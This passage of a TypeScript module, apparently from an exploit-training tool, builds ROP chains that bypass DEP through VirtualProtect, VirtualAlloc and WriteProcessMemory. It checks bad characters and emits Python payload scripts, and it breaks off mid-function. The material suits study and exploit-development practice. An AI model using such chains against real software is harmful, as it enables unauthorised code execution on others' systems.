import { CapabilityIndex } from "./capabilities";
import { RopGadget } from "./types";

// Native ROP chain construction over the semantic capability index. Covers the
// bread-and-butter case: loading registers with constant values (API argument
// setup). Each target register is written exactly once — via a single-slot xor
// zero, a shared multi-pop, or a single pop — so the chain is clobber-free and
// order-independent. It is a pure evidence emitter: it produces a chain layout as
// text, it does not write target memory.

// Shared reliability hint: returns false for an address in a module currently
// relocated off its preferred base (its address differs next run). Set for the
// duration of a solve/plan call. It steers both which LOCATION firstKnownAddress
// emits for a multi-module gadget, and which gadget the selectors prefer.
let stableAddressHint: ((address: bigint) => boolean) | undefined;

export function setStableAddressHint(hint: ((address: bigint) => boolean) | undefined): void {
  stableAddressHint = hint;
}

export function getStableAddressHint(): ((address: bigint) => boolean) | undefined {
  return stableAddressHint;
}

export function isAddressStable(address: bigint): boolean {
  return !stableAddressHint || stableAddressHint(address);
}

function gadgetStability(gadget: RopGadget): number {
  const addr = firstKnownAddress(gadget);
  return addr !== undefined && !isAddressStable(addr) ? 1 : 0; // 0 = stable (sorts first)
}

export interface ChainTarget {
  register: string;
  value: number;
}

export interface ChainStep {
  kind: "gadget" | "value";
  address?: bigint;
  value?: number;
  // Full-width value for 64-bit (x64) words, where `value` (a JS number) cannot
  // represent the top bits precisely. When set it takes precedence over `value`
  // in emission and verification. x86 words leave it unset and keep using
  // `value`, so all existing behavior is unchanged.
  valueBig?: bigint;
  // When set, this stack word is an operator-supplied placeholder (e.g. a
  // runtime-dependent address) rather than a resolved constant.
  placeholder?: string;
  comment: string;
}

export interface FlatFrameInput {
  value?: number;
  placeholder: string;
  comment: string;
}

export interface FlatFramePlan {
  steps: ChainStep[];
  placeholders: string[];
  badcharViolations: string[];
  warnings: string[];
  badchars: number[];
  stackBytes: number;
}

export interface ChainPlan {
  steps: ChainStep[];
  satisfied: string[];
  unsatisfied: Array<{ register: string; reason: string }>;
  stackBytes: number;
}

export function firstKnownAddress(gadget: RopGadget): bigint | undefined {
  const known = gadget.locations.filter((entry) => entry.virtualAddress !== undefined);
  if (known.length === 0) return undefined;
  // A gadget can appear in several modules; prefer a location in a stable
  // (preferred-base) module so the emitted address survives the next run.
  if (stableAddressHint) {
    const stable = known.find((entry) => stableAddressHint!(BigInt(entry.virtualAddress!)));
    if (stable) return BigInt(stable.virtualAddress!);
  }
  const location = known[0];
  return location?.virtualAddress !== undefined ? BigInt(location.virtualAddress) : undefined;
}

// Returns the number of extra bytes `ret imm` skips (0 for plain `ret`, -1 if
// the gadget doesn't end in ret at all).
export function retImmBytes(gadget: RopGadget): number {
  const last = gadget.instructions[gadget.instructions.length - 1];
  if (!last || last.mnemonic !== "ret") return -1;
  if (last.operands.length === 0) return 0;
  const text = last.operands[0].trim();
  const value = text.startsWith("0x") ? parseInt(text, 16) : parseInt(text, 10);
  return Number.isFinite(value) && value >= 0 ? value : -1;
}

export interface GadgetSelection {
  gadget: RopGadget;
  retImm: number;
}

export function retImmPadding(retImm: number): ChainStep[] {
  if (retImm <= 0) return [];
  const padWords = retImm / 4;
  const steps: ChainStep[] = [];
  for (let i = 0; i < padWords; i++) {
    steps.push({ kind: "value", value: 0x41414141, comment: `padding (ret ${retImm} compensation)` });
  }
  return steps;
}

// `ret N` pops the next return address, THEN skips N bytes — so its padding must
// sit AFTER the following gadget address, not before it. Recipes emit the padding
// immediately after the gadget for convenience; this pass moves each padding run
// past the gadget step that follows it, producing a correctly ordered chain.
export function fixRetImmPadding(steps: ChainStep[]): ChainStep[] {
  const isPad = (s: ChainStep): boolean => s.kind === "value" && typeof s.comment === "string" && s.comment.startsWith("padding (ret ");
  const out: ChainStep[] = [];
  let i = 0;
  while (i < steps.length) {
    if (isPad(steps[i])) {
      const run: ChainStep[] = [];
      while (i < steps.length && isPad(steps[i])) run.push(steps[i++]);
      if (i < steps.length && steps[i].kind === "gadget") {
        out.push(steps[i++]); // the return-address gadget the ret N lands on
        out.push(...run);      // then the bytes it skips
      } else {
        out.push(...run); // trailing padding (caller appends the continuation)
      }
    } else {
      out.push(steps[i++]);
    }
  }
  return out;
}

function isSinglePopRetLike(gadget: RopGadget, register: string): boolean {
  if (gadget.instructions.length !== 2) return false;
  const [pop, ret] = gadget.instructions;
  return (
    pop.mnemonic === "pop" &&
    pop.operands.length === 1 &&
    pop.operands[0].trim().toLowerCase() === register &&
    ret.mnemonic === "ret"
  );
}

function selectPopGadget(index: CapabilityIndex, register: string): GadgetSelection | undefined {
  const candidates = index
    .loadRegister(register)
    .filter((g) => isSinglePopRetLike(g, register) && firstKnownAddress(g) !== undefined);
  // Prefer stable (preferred-base) modules, then plain ret, then smallest ret imm.
  const plainRet = candidates.filter((g) => retImmBytes(g) === 0)
    .sort((a, b) => gadgetStability(a) - gadgetStability(b) || b.score - a.score)[0];
  if (plainRet) return { gadget: plainRet, retImm: 0 };
  const withImm = candidates.filter((g) => retImmBytes(g) > 0).sort((a, b) => {
    const stab = gadgetStability(a) - gadgetStability(b);
    if (stab !== 0) return stab;
    const diff = retImmBytes(a) - retImmBytes(b);
    return diff !== 0 ? diff : b.score - a.score;
  })[0];
  if (withImm) return { gadget: withImm, retImm: retImmBytes(withImm) };
  return undefined;
}

function isZeroRetLike(gadget: RopGadget, register: string): boolean {
  if (gadget.instructions.length !== 2) return false;
  const [xor, ret] = gadget.instructions;
  return (
    xor.mnemonic === "xor" &&
    xor.operands.length === 2 &&
    xor.operands[0].trim().toLowerCase() === register &&
    xor.operands[1].trim().toLowerCase() === register &&
    ret.mnemonic === "ret"
  );
}

function selectZeroGadget(index: CapabilityIndex, register: string): GadgetSelection | undefined {
  const candidates = index
    .zeroRegister(register)
    .filter((g) => isZeroRetLike(g, register) && firstKnownAddress(g) !== undefined);
  const plainRet = candidates.filter((g) => retImmBytes(g) === 0).sort((a, b) => b.score - a.score)[0];
  if (plainRet) return { gadget: plainRet, retImm: 0 };
  const withImm = candidates.filter((g) => retImmBytes(g) > 0).sort((a, b) => {
    const diff = retImmBytes(a) - retImmBytes(b);
    return diff !== 0 ? diff : b.score - a.score;
  })[0];
  if (withImm) return { gadget: withImm, retImm: retImmBytes(withImm) };
  return undefined;
}

interface PopSequenceInfo {
  registers: string[];
  retImm: number;
}

function popSequenceInfo(gadget: RopGadget): PopSequenceInfo | undefined {
  const instructions = gadget.instructions;
  if (instructions.length < 2) return undefined;
  const imm = retImmBytes(gadget);
  if (imm < 0) return undefined;
  const registers: string[] = [];
  for (let index = 0; index < instructions.length - 1; index += 1) {
    const step = instructions[index];
    if (step.mnemonic !== "pop" || step.operands.length !== 1) return undefined;
    registers.push(step.operands[0].trim().toLowerCase());
  }
  return { registers, retImm: imm };
}

function valueComment(register: string, value: number): string {
  return `${register} = 0x${(value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`;
}

// Plan a register-setup chain. Each target register is written exactly once, so
// the chain is clobber-free regardless of gadget order. Three passes, cheapest
// first: zero via `xor reg, reg ; ret`; co-satisfy several registers with one
// multi-pop gadget; then a single `pop reg ; ret` per remaining register.
export type ValueSolverFn = (index: CapabilityIndex, register: string, value: number, badchars: number[]) => { steps: ChainStep[] } | undefined;

export function planRegisterSetup(index: CapabilityIndex, targets: ChainTarget[], badchars: number[] = [], valueSolver?: ValueSolverFn): ChainPlan {
  const steps: ChainStep[] = [];
  const satisfied: string[] = [];
  const unsatisfied: Array<{ register: string; reason: string }> = [];

  const remaining = new Map<string, number>();
  const order: string[] = [];
  for (const target of targets) {
    const register = target.register.trim().toLowerCase();
    if (!remaining.has(register)) {
      order.push(register);
    }
    remaining.set(register, target.value >>> 0);
  }

  // Pass 0: zero registers whose target value is 0 with a single-slot xor gadget.
  for (const register of order) {
    if (remaining.get(register) !== 0) {
      continue;
    }
    const selection = selectZeroGadget(index, register);
    if (selection) {
      const retSuffix = selection.retImm > 0 ? ` ${selection.retImm}` : "";
      steps.push({ kind: "gadget", address: firstKnownAddress(selection.gadget)!, comment: `xor ${register}, ${register} ; ret${retSuffix} (${register} = 0)` });
      steps.push(...retImmPadding(selection.retImm));
      satisfied.push(register);
      remaining.delete(register);
    }
  }

  // Pass 1: co-satisfy with multi-pop gadgets whose popped registers are all
  // distinct and all still-remaining targets (so nothing else is clobbered).
  const popSequences = index.gadgets
    .map((gadget) => ({ gadget, info: popSequenceInfo(gadget) }))
    .filter((entry): entry is { gadget: RopGadget; info: PopSequenceInfo } =>
      entry.info !== undefined && entry.info.registers.length >= 2 && firstKnownAddress(entry.gadget) !== undefined);

  let progressed = true;
  while (progressed) {
    progressed = false;
    let best: { gadget: RopGadget; info: PopSequenceInfo } | undefined;
    for (const candidate of popSequences) {
      const { registers } = candidate.info;
      const distinct = new Set(registers).size === registers.length;
      if (!distinct || !registers.every((register) => remaining.has(register))) {
        continue;
      }
      // Prefer plain ret over ret imm, then more registers, then higher score.
      if (!best
        || candidate.info.retImm < best.info.retImm
        || (candidate.info.retImm === best.info.retImm && registers.length > best.info.registers.length)
        || (candidate.info.retImm === best.info.retImm && registers.length === best.info.registers.length && candidate.gadget.score > best.gadget.score)) {
        best = candidate;
      }
    }
    if (best) {
      const retSuffix = best.info.retImm > 0 ? ` ${best.info.retImm}` : "";
      steps.push({ kind: "gadget", address: firstKnownAddress(best.gadget)!, comment: `${best.info.registers.map((register) => `pop ${register}`).join(" ; ")} ; ret${retSuffix}` });
      for (const register of best.info.registers) {
        const value = remaining.get(register)! >>> 0;
        steps.push({ kind: "value", value, comment: valueComment(register, value) });
        satisfied.push(register);
        remaining.delete(register);
      }
      steps.push(...retImmPadding(best.info.retImm));
      progressed = true;
    }
  }

  // Pass 2: a single pop ; ret for each register still remaining.
  for (const register of order) {
    if (!remaining.has(register)) {
      continue;
    }
    const selection = selectPopGadget(index, register);
    if (!selection) {
      const reason = index.loadRegister(register).length > 0
        ? "only multi-pop or address-less load gadgets available"
        : "no pop gadget found for register";
      unsatisfied.push({ register, reason });
      remaining.delete(register);
      continue;
    }
    const value = remaining.get(register)! >>> 0;
    const retSuffix = selection.retImm > 0 ? ` ${selection.retImm}` : "";
    steps.push({ kind: "gadget", address: firstKnownAddress(selection.gadget)!, comment: `pop ${register} ; ret${retSuffix}` });
    steps.push({ kind: "value", value, comment: valueComment(register, value) });
    steps.push(...retImmPadding(selection.retImm));
    satisfied.push(register);
    remaining.delete(register);
  }

  // Pass 3: try arithmetic value construction for unsatisfied registers.
  if (valueSolver && unsatisfied.length > 0) {
    const resolved: number[] = [];
    for (let i = 0; i < unsatisfied.length; i++) {
      const { register } = unsatisfied[i];
      const target = targets.find((t) => t.register.toLowerCase() === register.toLowerCase());
      if (!target) continue;
      const recipe = valueSolver(index, register, target.value, badchars);
      if (recipe) {
        steps.push(...recipe.steps);
        satisfied.push(register);
        resolved.push(i);
      }
    }
    for (let j = resolved.length - 1; j >= 0; j--) {
      unsatisfied.splice(resolved[j], 1);
    }
  }

  return { steps, satisfied, unsatisfied, stackBytes: steps.length * 4 };
}

export type PointerSize = 4 | 8;

export function hex32(value: bigint | number): string {
  const asBig = typeof value === "bigint" ? value : BigInt(value >>> 0);
  return `0x${asBig.toString(16).toUpperCase().padStart(8, "0")}`;
}

/**
 * Format a stack word as a 0x-prefixed hex literal padded to the architecture's
 * pointer width (8 hex digits on x86, 16 on x64). The 4-byte path delegates to
 * hex32 so x86 output is byte-for-byte unchanged.
 */
export function hexWord(value: bigint | number, pointerSize: PointerSize = 4): string {
  if (pointerSize === 4) return hex32(value);
  const asBig = typeof value === "bigint"
    ? BigInt.asUintN(64, value)
    : BigInt.asUintN(64, BigInt(Math.trunc(value)));
  return `0x${asBig.toString(16).toUpperCase().padStart(16, "0")}`;
}

/** struct.pack format code for one stack word at the given pointer width. */
export function packFormat(pointerSize: PointerSize = 4): "<I" | "<Q" {
  return pointerSize === 8 ? "<Q" : "<I";
}

export function formatChainPython(plan: { steps: ChainStep[] }, pointerSize: PointerSize = 4): string[] {
  const fmt = packFormat(pointerSize);
  const lines = ["from struct import pack", 'rop = b""'];
  for (const step of plan.steps) {
    const word = step.kind === "gadget"
      ? hexWord(step.address!, pointerSize)
      : step.placeholder ?? hexWord(step.valueBig ?? step.value!, pointerSize);
    lines.push(`rop += pack("${fmt}", ${word})  # ${step.comment}`);
  }
  return lines;
}

export interface ExportableEmission {
  planId: number;
  strategy: string;
  shape: string;
  gadgets: Array<{
    capability: string;
    address: bigint;
    module: string;
    sequence: string;
  }>;
}

export interface ExportableSynthesis {
  planId: number;
  strategy: string;
  shape: string;
  entryPath: string;
  status: string;
  slots: Array<{ offset: number; role: string; step: ChainStep }>;
  placeholders: string[];
  violations: string[];
}

export function formatEmitPython(emit: ExportableEmission, pointerSize: PointerSize = 4): string[] {
  const lines: string[] = [
    `# Gadget assignment for plan ${emit.planId}: ${emit.strategy} / ${emit.shape}`,
    `# Generated by osed-windbg`,
    "",
    "from struct import pack",
    "",
    "# --- Gadget addresses ---",
  ];
  for (const g of emit.gadgets) {
    const name = g.capability.toLowerCase().replace(/_/g, "_");
    lines.push(`${name} = ${hexWord(g.address, pointerSize)}  # ${g.sequence} [${g.module}]`);
  }
  return lines;
}

export function formatSynthesisPython(synth: ExportableSynthesis, pointerSize: PointerSize = 4): string[] {
  const lines: string[] = [
    `# Stack layout for plan ${synth.planId}: ${synth.strategy} / ${synth.shape}`,
    `# Entry path: ${synth.entryPath}`,
    `# Status: ${synth.status}`,
  ];
  if (synth.placeholders.length > 0) {
    lines.push(`# TODO: resolve placeholders: ${synth.placeholders.join(", ")}`);
  }
  for (const v of synth.violations) {
    lines.push(`# WARNING: ${v}`);
  }
  lines.push("");
  lines.push("from struct import pack");
  lines.push('payload = b""');
  const fmt = packFormat(pointerSize);
  for (const slot of synth.slots) {
    const word = slot.step.kind === "gadget"
      ? hexWord(slot.step.address!, pointerSize)
      : slot.step.placeholder ?? hexWord(slot.step.valueBig ?? slot.step.value!, pointerSize);
    const offsetLabel = slot.offset < 0 ? `${slot.offset}` : `+${slot.offset}`;
    lines.push(`payload += pack("${fmt}", ${word})  # [${offsetLabel}] ${slot.role}: ${slot.step.comment}`);
  }
  return lines;
}

export function formatExportPython(
  emit: ExportableEmission,
  synth?: ExportableSynthesis,
  pointerSize: PointerSize = 4,
): string[] {
  const lines: string[] = [
    "#!/usr/bin/env python3",
    `# osed-windbg ROP export — plan ${emit.planId}: ${emit.strategy} / ${emit.shape}`,
    "#",
  ];
  if (synth) {
    lines.push(...formatSynthesisPython(synth, pointerSize));
  } else {
    lines.push(...formatEmitPython(emit, pointerSize));
    lines.push("");
    lines.push("# Run rop.synthesize() to get the full stack layout.");
  }
  lines.push("");
  return lines;
}

function uniqueBytes(values: number[] | undefined): number[] {
  const seen = new Set<number>();
  for (const value of values ?? []) {
    if (Number.isInteger(value) && value >= 0 && value <= 0xff) {
      seen.add(value & 0xff);
    }
  }
  return [...seen].sort((a, b) => a - b);
}

function badcharHits(value: number, badchars: number[]): number[] {
  if (badchars.length === 0) {
    return [];
  }
  const bad = new Set(badchars);
  const hits: number[] = [];
  const word = value >>> 0;
  for (let offset = 0; offset < 4; offset += 1) {
    const byte = (word >>> (offset * 8)) & 0xff;
    if (bad.has(byte) && !hits.includes(byte)) {
      hits.push(byte);
    }
  }
  return hits;
}

function byteList(bytes: number[]): string {
  return bytes.map((byte) => `0x${byte.toString(16).toUpperCase().padStart(2, "0")}`).join(", ");
}

function planFlatStdcallFrame(entries: FlatFrameInput[], badchars?: number[]): FlatFramePlan {
  const normalizedBadchars = uniqueBytes(badchars);
  const placeholders = new Set<string>();
  const badcharViolations: string[] = [];
  const warnings: string[] = [];
  const steps = entries.map((entry): ChainStep => {
    if (entry.value === undefined) {
      placeholders.add(entry.placeholder);
      warnings.push(`${entry.placeholder}: placeholder value must be checked against badchars after resolution.`);
      return { kind: "value", placeholder: entry.placeholder, comment: entry.comment };
    }

    const value = entry.value >>> 0;
    const hits = badcharHits(value, normalizedBadchars);
    if (hits.length > 0) {
      badcharViolations.push(`${entry.comment}: ${hex32(value)} contains badchar byte(s) ${byteList(hits)} in little-endian form.`);
    }
    return { kind: "value", value, comment: entry.comment };
  });

  return {
    steps,
    placeholders: [...placeholders],
    badcharViolations,
    warnings: [...warnings, ...badcharViolations],
    badchars: normalizedBadchars,
    stackBytes: steps.length * 4,
  };
}

// ---- Flat stdcall frames ---------------------------------------------------
//
// These emit the simplest DEP-bypass layout: the overwritten return address
// points directly to the API, followed by the API return address and arguments.
// No gadgets or loaded ROP corpus are required. Every argument must be supplied
// explicitly, and every concrete dword can be checked against the caller's
// current bad-character set.

export interface VirtualProtectFrameParams {
  virtualProtect?: number;
  returnAddress?: number;
  lpAddress?: number;
  dwSize?: number;
  flNewProtect?: number;
  writable?: number;
  badchars?: number[];
}

export function planVirtualProtectFrame(params: VirtualProtectFrameParams = {}): FlatFramePlan {
  return planFlatStdcallFrame([
    { value: params.virtualProtect, placeholder: "VIRTUALPROTECT", comment: "ret target: VirtualProtect" },
    { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after VirtualProtect" },
    { value: params.lpAddress, placeholder: "LP_ADDRESS", comment: "lpAddress" },
    { value: params.dwSize ?? 0x201, placeholder: "DW_SIZE", comment: "dwSize" },
    { value: params.flNewProtect ?? 0x40, placeholder: "FL_NEW_PROTECT", comment: "flNewProtect = PAGE_EXECUTE_READWRITE" },
    { value: params.writable, placeholder: "WRITABLE", comment: "lpflOldProtect (writable dummy)" },
  ], params.badchars);
}

export interface WriteProcessMemoryFrameParams {
  writeProcessMemory?: number;
  returnAddress?: number;
  hProcess?: number;
  lpBaseAddress?: number;
  lpBuffer?: number;
  nSize?: number;
  writable?: number;
  badchars?: number[];
}

export function planWriteProcessMemoryFrame(params: WriteProcessMemoryFrameParams = {}): FlatFramePlan {
  return planFlatStdcallFrame([
    { value: params.writeProcessMemory, placeholder: "WRITEPROCESSMEMORY", comment: "ret target: WriteProcessMemory" },
    { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after WriteProcessMemory" },
    { value: params.hProcess ?? 0xffffffff, placeholder: "HPROCESS", comment: "hProcess = GetCurrentProcess() pseudo-handle" },
    { value: params.lpBaseAddress, placeholder: "LP_BASE_ADDRESS", comment: "lpBaseAddress (executable destination)" },
    { value: params.lpBuffer, placeholder: "LP_BUFFER", comment: "lpBuffer (source shellcode)" },
    { value: params.nSize, placeholder: "NSIZE", comment: "nSize" },
    { value: params.writable, placeholder: "WRITABLE", comment: "lpNumberOfBytesWritten (writable dummy)" },
  ], params.badchars);
}

export interface VirtualAllocFrameParams {
  virtualAlloc?: number;
  returnAddress?: number;
  lpAddress?: number;
  dwSize?: number;
  flAllocationType?: number;
  flProtect?: number;
  badchars?: number[];
}

export function planVirtualAllocFrame(params: VirtualAllocFrameParams = {}): FlatFramePlan {
  return planFlatStdcallFrame([
    { value: params.virtualAlloc, placeholder: "VIRTUALALLOC", comment: "ret target: VirtualAlloc" },
    { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after VirtualAlloc" },
    { value: params.lpAddress, placeholder: "LP_ADDRESS", comment: "lpAddress" },
    { value: params.dwSize ?? 0x201, placeholder: "DW_SIZE", comment: "dwSize" },
    { value: params.flAllocationType ?? 0x1000, placeholder: "FL_ALLOCATION_TYPE", comment: "flAllocationType = MEM_COMMIT" },
    { value: params.flProtect ?? 0x40, placeholder: "FL_PROTECT", comment: "flProtect = PAGE_EXECUTE_READWRITE" },
  ], params.badchars);
}

// ---- LoadLibraryA flat frame ------------------------------------------------

export interface LoadLibraryAFrameParams {
  loadLibraryA?: number;
  returnAddress?: number;
  lpLibFileName?: number;
  badchars?: number[];
}

export function planLoadLibraryAFrame(params: LoadLibraryAFrameParams = {}): FlatFramePlan {
  return planFlatStdcallFrame([
    { value: params.loadLibraryA, placeholder: "LOADLIBRARYA", comment: "ret target: LoadLibraryA" },
    { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after LoadLibraryA" },
    { value: params.lpLibFileName, placeholder: "LP_LIBFILENAME", comment: "lpLibFileName (pointer to DLL name string)" },
  ], params.badchars);
}

// ---- GetProcAddress flat frame ----------------------------------------------

export interface GetProcAddressFrameParams {
  getProcAddress?: number;
  returnAddress?: number;
  hModule?: number;
  lpProcName?: number;
  badchars?: number[];
}

export function planGetProcAddressFrame(params: GetProcAddressFrameParams = {}): FlatFramePlan {
  return planFlatStdcallFrame([
    { value: params.getProcAddress, placeholder: "GETPROCADDRESS", comment: "ret target: GetProcAddress" },
    { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after GetProcAddress" },
    { value: params.hModule, placeholder: "HMODULE", comment: "hModule (from LoadLibraryA return value)" },
    { value: params.lpProcName, placeholder: "LP_PROCNAME", comment: "lpProcName (pointer to function name string)" },
  ], params.badchars);
}

// ---- PUSHAD goal templates (DEP bypass techniques) -------------------------
//
// Each template expands a classic DEP-bypass into concrete register-setup
// targets, resolves every pop and the pushad;ret gadget from the (live) corpus
// at real addresses, and leaves named placeholders only for genuinely
// runtime-dependent values. They emit chains as evidence — never write target
// memory.
//
// In direct mode, after `pushad ; ret`, the stack (low -> high) is:
//   [EDI] [ESI] [EBP] [ESP] [EBX] [EDX] [ECX] [EAX]
// `ret` pops EDI into EIP, so EDI = the API to call. The remaining 7 words
// form [return_addr(ESI)][param1(EBP)][param2(ESP)][param3(EBX)][param4(EDX)]
// [param5(ECX)][unused(EAX)]. ESP is the saved stack pointer — not directly
// settable, but often "good enough" as a size or address argument.
//
// In RET-slide mode, EDI is a plain `ret` gadget and ESI is the API. That extra
// hop shifts the stdcall frame to [return_addr(EBP)][param1(ESP)][param2(EBX)]
// [param3(EDX)][param4(ECX)][param5(EAX)]. This is the common VirtualProtect
// PUSHAD layout because saved ESP becomes lpAddress and EBX can carry dwSize.

export type PushadDispatchMode = "direct" | "ret-slide";

export interface PushadPlan {
  steps: ChainStep[];
  satisfied: string[];
  unsatisfied: Array<{ register: string; reason: string }>;
  placeholders: string[];
  constraints: string[];
  hasPushad: boolean;
  mode: PushadDispatchMode;
  stackBytes: number;
}

interface RegisterSpec {
  register: string;
  value?: number;
  placeholder?: string;
  missingReason?: string;
  meaning: string;
}

function isPushadRet(gadget: RopGadget): boolean {
  if (gadget.instructions.length !== 2) {
    return false;
  }
  const [pushad, ret] = gadget.instructions;
  return pushad.mnemonic === "pushad" && ret.mnemonic === "ret" && ret.operands.length === 0;
}

function findPushadRet(index: CapabilityIndex): RopGadget | undefined {
  return index.gadgets
    .filter((gadget) => isPushadRet(gadget) && firstKnownAddress(gadget) !== undefined)
    .sort((a, b) => gadgetStability(a) - gadgetStability(b) || b.score - a.score)[0];
}

function isPlainRet(gadget: RopGadget): boolean {
  return gadget.instructions.length === 1 && gadget.instructions[0].mnemonic === "ret" && gadget.instructions[0].operands.length === 0;
}

function findPlainRet(index: CapabilityIndex): RopGadget | undefined {
  return index.gadgets
    .filter((gadget) => isPlainRet(gadget) && firstKnownAddress(gadget) !== undefined)
    .sort((a, b) => gadgetStability(a) - gadgetStability(b) || b.score - a.score)[0];
}

function named(value: number | undefined, placeholder: string): Pick<RegisterSpec, "value" | "placeholder"> {
  return value === undefined ? { placeholder } : { value: value >>> 0 };
}

// Builds the null-tainted register values for a PUSHAD frame via the register
// setup engine (injected to avoid an import cycle). Returns the construction
// steps, the registers it finalized, and any it could not build.
export type RegisterSetupFn = (
  index: CapabilityIndex,
  targets: Record<string, number>,
  badchars: number[],
  preferStable?: (address: bigint) => boolean,
) => { steps: ChainStep[]; ordered: string[]; unresolved: Array<{ register: string; reason: string }> };

function hasBadchar(value: number, badchars: Set<number>): boolean {
  const w = value >>> 0;
  for (let i = 0; i < 4; i++) {
    if (badchars.has((w >>> (i * 8)) & 0xff)) return true;
  }
  return false;
}

function planPushadChain(
  index: CapabilityIndex,
  specs: RegisterSpec[],
  label: string,
  mode: PushadDispatchMode,
  constraints: string[] = [],
  badchars: number[] = [],
  setupSolver?: RegisterSetupFn,
  preferStable?: (address: bigint) => boolean,
): PushadPlan {
  const steps: ChainStep[] = [];
  const satisfied: string[] = [];
  const unsatisfied: Array<{ register: string; reason: string }> = [];
  const placeholders = new Set<string>();
  const bc = new Set(badchars.map((b) => b & 0xff));

  // Partition: numeric values that carry a badchar must be constructed
  // arithmetically (a direct pop would place a literal null/badchar word on the
  // stack, which dies on delivery). Everything else is a clean direct pop.
  const taintedTargets: Record<string, number> = {};
  const directSpecs: RegisterSpec[] = [];
  for (const spec of specs) {
    if (spec.missingReason) {
      unsatisfied.push({ register: spec.register, reason: spec.missingReason });
    } else if (spec.placeholder === undefined && spec.value !== undefined && bc.size > 0 && hasBadchar(spec.value, bc)) {
      taintedTargets[spec.register] = spec.value >>> 0;
    } else {
      directSpecs.push(spec);
    }
  }

  // Construct the tainted registers FIRST, so the later clean single-pops (which
  // write only their own register) overwrite any scratch junk the construction
  // left behind and never clobber a constructed value.
  if (Object.keys(taintedTargets).length > 0) {
    if (!setupSolver) {
      for (const [register, value] of Object.entries(taintedTargets)) {
        unsatisfied.push({ register, reason: `value ${hex32(value)} contains badchars and no value solver is available to construct it` });
      }
    } else {
      const setup = setupSolver(index, taintedTargets, badchars, preferStable);
      steps.push(...setup.steps);
      satisfied.push(...setup.ordered);
      unsatisfied.push(...setup.unresolved);
    }
  }

  for (const spec of directSpecs) {
    const selection = selectPopGadget(index, spec.register);
    if (!selection) {
      const reason = index.loadRegister(spec.register).length > 0
        ? "only multi-pop or address-less load gadgets available"
        : "no pop gadget found for register";
      unsatisfied.push({ register: spec.register, reason });
      continue;
    }
    const retSuffix = selection.retImm > 0 ? ` ${selection.retImm}` : "";
    steps.push({ kind: "gadget", address: firstKnownAddress(selection.gadget)!, comment: `pop ${spec.register} ; ret${retSuffix}` });
    if (spec.placeholder) {
      placeholders.add(spec.placeholder);
      steps.push({ kind: "value", placeholder: spec.placeholder, comment: `${spec.register} = ${spec.placeholder} (${spec.meaning})` });
    } else {
      steps.push({ kind: "value", value: spec.value! >>> 0, comment: `${spec.register} = ${hex32(spec.value!)} (${spec.meaning})` });
    }
    steps.push(...retImmPadding(selection.retImm));
    satisfied.push(spec.register);
  }

  const pushad = findPushadRet(index);
  if (pushad) {
    steps.push({ kind: "gadget", address: firstKnownAddress(pushad)!, comment: `pushad ; ret (builds the ${label} call frame and dispatches)` });
  } else {
    unsatisfied.push({ register: "pushad", reason: "no pushad ; ret gadget in corpus" });
  }

  const finalSteps = fixRetImmPadding(steps);
  return {
    steps: finalSteps,
    satisfied,
    unsatisfied,
    placeholders: [...placeholders],
    constraints,
    hasPushad: pushad !== undefined,
    mode,
    stackBytes: finalSteps.length * 4,
  };
}

// -- VirtualProtect(lpAddress, dwSize, flNewProtect, lpflOldProtect) ----------

export interface VirtualProtectParams {
  virtualProtect?: number;
  retGadget?: number;
  returnAddress?: number;
  lpAddress?: number;
  dwSize?: number;
  writable?: number;
  flNewProtect?: number;
  mode?: PushadDispatchMode;
  badchars?: number[];
}

export type VirtualProtectPlan = PushadPlan;

function virtualProtectDirectSpecs(params: VirtualProtectParams): RegisterSpec[] {
  const flNewProtect = (params.flNewProtect ?? 0x40) >>> 0;
  return [
    { register: "edi", ...named(params.virtualProtect, "VIRTUALPROTECT"), meaning: "VirtualProtect (RET dispatches here)" },
    { register: "esi", ...named(params.returnAddress, "RETURN_ADDR"), meaning: "return address after VirtualProtect (e.g. jmp esp)" },
    { register: "ebp", ...named(params.lpAddress, "LP_ADDRESS"), meaning: "lpAddress (shellcode start)" },
    { register: "ebx", value: flNewProtect, meaning: "flNewProtect = PAGE_EXECUTE_READWRITE" },
    { register: "edx", ...named(params.writable, "WRITABLE"), meaning: "lpflOldProtect (writable dummy)" },
    { register: "ecx", ...named(params.writable, "WRITABLE"), meaning: "unused by VirtualProtect (writable)" },
    { register: "eax", value: 0x90909090, meaning: "unused by VirtualProtect (junk)" },
  ];
}

function virtualProtectRetSlideSpecs(params: VirtualProtectParams, retGadget: RopGadget | undefined): RegisterSpec[] {
  const retAddress = params.retGadget !== undefined ? params.retGadget >>> 0 : (retGadget ? Number(firstKnownAddress(retGadget)!) : undefined);
  const dwSize = (params.dwSize ?? 0x201) >>> 0;
  const flNewProtect = (params.flNewProtect ?? 0x40) >>> 0;
  return [
    {
      register: "edi",
      ...(retAddress === undefined ? {} : { value: retAddress }),
      missingReason: retAddress === undefined ? "no plain ret gadget in corpus for RET-slide dispatch" : undefined,
      meaning: "RET-slide gadget (first ret pops ESI into EIP)",
    },
    { register: "esi", ...named(params.virtualProtect, "VIRTUALPROTECT"), meaning: "VirtualProtect (called by RET-slide)" },
    { register: "ebp", ...named(params.returnAddress, "RETURN_ADDR"), meaning: "return address after VirtualProtect (e.g. jmp esp)" },
    { register: "ebx", value: dwSize, meaning: "dwSize" },
    { register: "edx", value: flNewProtect, meaning: "flNewProtect = PAGE_EXECUTE_READWRITE" },
    { register: "ecx", ...named(params.writable, "WRITABLE"), meaning: "lpflOldProtect (writable dummy)" },
    { register: "eax", value: 0x90909090, meaning: "unused by VirtualProtect (junk)" },
  ];
}

export function planVirtualProtect(index: CapabilityIndex, params: VirtualProtectParams = {}, setupSolver?: RegisterSetupFn, preferStable?: (address: bigint) => boolean): VirtualProtectPlan {
  const mode = params.mode ?? "ret-slide";
  const badchars = params.badchars ?? [];
  const prevHint = getStableAddressHint();
  setStableAddressHint(preferStable ?? prevHint);
  try {
    if (mode === "direct") {
      return planPushadChain(index, virtualProtectDirectSpecs(params), "VirtualProtect", "direct", [
        "direct PUSHAD mode uses saved ESP as dwSize; verify the saved stack pointer is an acceptable size argument before using the chain.",
      ], badchars, setupSolver, preferStable);
    }
    return planPushadChain(index, virtualProtectRetSlideSpecs(params, findPlainRet(index)), "VirtualProtect", "ret-slide", [
